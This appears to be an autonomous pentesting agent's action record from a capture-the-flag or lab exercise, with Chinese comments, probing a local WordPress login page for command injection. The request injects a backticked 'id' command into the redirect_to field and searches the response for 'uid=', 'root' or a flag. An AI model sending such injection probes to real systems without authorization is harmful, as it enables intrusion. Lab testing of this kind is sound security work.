# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 测试redirect_to参数命令注入回显与时间延迟

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~15s, 检测redirect_to参数是否存在命令注入","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"headers":"Cookie: wordpress_test_cookie=WP+Cookie+check","keyword":"uid=","method":"POST","post-params":"log=admin\u0026pwd=x\u0026wp-submit=Acceder\u0026redirect_to=http%3A%2F%2F127.0.0.1%3A32798%2Fwp-admin%2F%60id%60\u0026testcookie=1","redirect-times":0,"regexp-match":"uid=|root|www-data|flag\\{","show-request":"yes","timeout":15,"url":"http://127.0.0.1:32798/wp-login.php"},"human_readable_thought":"测试redirect_to参数命令注入回显与时间延迟","identifier":"cmdi_test_redirect_to_param","next_movements":[{"id":"cmdi_test_other_params","op":"doing"}]}
```

